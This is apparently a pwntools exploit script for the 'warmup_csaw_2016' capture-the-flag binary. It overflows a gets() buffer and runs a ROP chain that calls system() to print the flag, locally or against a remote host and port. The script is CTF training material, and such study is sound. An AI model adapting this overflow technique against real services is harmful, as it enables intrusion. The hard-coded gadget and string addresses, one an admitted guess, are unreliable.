#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
warmup_csaw_2016 - Stack Buffer Overflow Exploit (AI-Enhanced Version)
================================================================================

Target Binary: warmup_csaw_2016 (64-bit ELF, x86-64)
Vulnerability Type: Stack Buffer Overflow
Architecture: x86-64 (64-bit Linux)

Binary Protections:
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled (but has RWX segments)
    PIE:        No PIE (0x400000)

Vulnerability Analysis:
    The main() function uses gets() to read user input into a 0x40-byte stack
    buffer without any bounds checking. This allows an attacker to overflow
    the buffer and overwrite the return address.

    The binary contains:
    - system() @ PLT: 0x4004d0
    - String "cat flag.txt" @ 0x40060d

Exploitation Strategy:
    1. Send 0x48 bytes of padding (0x40 buffer + 8 bytes saved rbp)
    2. Construct ROP chain: pop rdi; ret -> "cat flag.txt" -> system()
    3. When main() returns, it executes system("cat flag.txt")

Memory Layout:
    [buffer 0x40 bytes] [saved rbp 8 bytes] [ROP chain]

ROP Chain:
    pop rdi; ret    <- set first argument
    0x40060d        <- pointer to "cat flag.txt"
    system@plt      <- call system()

Author: AI Security Analysis
Date: 2026-05-10
================================================================================
"""

from pwn import *
import argparse

# Context setup for 64-bit x86
context.arch = 'amd64'
context.os = 'linux'
context.log_level = 'info'

# Configuration
BINARY_PATH = './warmup_csaw_2016'


class WarmupCSAW2016Exploit:
    """Exploit class for warmup_csaw_2016 stack overflow vulnerability"""

    def __init__(self, target=None, port=None, debug=False):
        """
        Initialize exploit

        Args:
            target: Remote host IP (None for local)
            port: Remote port (None for local)
            debug: Enable GDB debugging
        """
        self.target = target
        self.port = port
        self.debug = debug
        self.io = None

    def connect(self):
        """Establish connection to target"""
        if self.target and self.port:
            self.io = remote(self.target, self.port)
            log.info(f"Connected to {self.target}:{self.port}")
        else:
            self.io = process(BINARY_PATH)
            log.info("Started local process")

            if self.debug:
                gdb.attach(self.io, '''
                    b *0x40069e
                    c
                ''')

    def find_gadgets(self):
        """
        Find necessary ROP gadgets in the binary

        We need:
        - pop rdi; ret (to set first argument for system())
        """
        elf = ELF(BINARY_PATH, checksec=False)

        # Common gadget addresses - need to verify with actual binary
        # pop rdi; ret is typically found in __libc_csu_init
        # For this binary, we need to search

        log.info("Searching for ROP gadgets...")

        # Try to find pop rdi gadget
        # Common pattern: look in __libc_csu_init
        try:
            rop = ROP(elf)
            pop_rdi = rop.find_gadgets(['pop rdi', 'ret'])[0]
            log.success(f"Found pop rdi; ret @ {hex(pop_rdi)}")
        except:
            # Fallback: manually search or use known address
            pop_rdi = 0x400711  # Common location, verify with analysis
            log.warning(f"Using fallback pop rdi @ {hex(pop_rdi)}")

        return pop_rdi

    def exploit(self):
        """
        Execute the stack overflow exploit

        The main() function has a stack buffer of 0x40 bytes.
        gets() reads unlimited input, allowing us to overflow.

        Stack layout:
        - buffer: 0x40 bytes
        - saved rbp: 8 bytes
        - return address: 8 bytes

        Total padding needed: 0x40 + 8 = 0x48 bytes
        """
        log.info("=" * 60)
        log.info("Starting Stack Buffer Overflow Exploit")
        log.info("=" * 60)

        # Key addresses
        system_plt = 0x4004d0
        cat_flag_str = 0x40060d  # "cat flag.txt"

        log.info(f"system@plt: {hex(system_plt)}")
        log.info(f"'cat flag.txt' string: {hex(cat_flag_str)}")

        # Find ROP gadgets
        pop_rdi = self.find_gadgets()

        # Construct payload
        # 0x48 bytes padding + ROP chain
        padding = b'A' * 0x40
        saved_rbp = b'B' * 8

        # ROP chain
        rop_chain = p64(pop_rdi)      # pop rdi; ret
        rop_chain += p64(cat_flag_str)  # argument: "cat flag.txt"
        rop_chain += p64(system_plt)    # call system()

        payload = padding + saved_rbp + rop_chain

        log.info(f"Payload size: {len(payload)} bytes")
        log.info(f"Offset to return address: 0x48 (72 bytes)")
        log.info(f"ROP chain length: {len(rop_chain)} bytes")

        # Send payload
        log.info("Sending payload...")
        self.io.sendline(payload)

        log.success("Payload sent! Waiting for flag...")

        # Receive output
        try:
            output = self.io.recvall(timeout=5)
            log.success(f"Output:\n{output.decode(errors='ignore')}")
        except:
            pass

        return self.io

    def interactive(self):
        """Enter interactive mode"""
        self.io.interactive()


def main():
    """Main entry point"""
    parser = argparse.ArgumentParser(
        description='warmup_csaw_2016 Stack Overflow Exploit',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
    Local exploitation:
        python3 exp.py

    Remote exploitation:
        python3 exp.py -t 192.168.1.1 -p 9999

    Debug mode:
        python3 exp.py -d
        """
    )
    parser.add_argument('-t', '--target', help='Remote target IP')
    parser.add_argument('-p', '--port', type=int, help='Remote target port')
    parser.add_argument('-d', '--debug', action='store_true',
                        help='Enable GDB debugging')

    args = parser.parse_args()

    # Create and run exploit
    exploit = WarmupCSAW2016Exploit(
        target=args.target,
        port=args.port,
        debug=args.debug
    )

    try:
        exploit.connect()
        exploit.exploit()
        exploit.interactive()

    except KeyboardInterrupt:
        log.info("Exploit interrupted by user")
    except Exception as e:
        log.error(f"Exploit failed: {e}")
        raise


if __name__ == "__main__":
    main()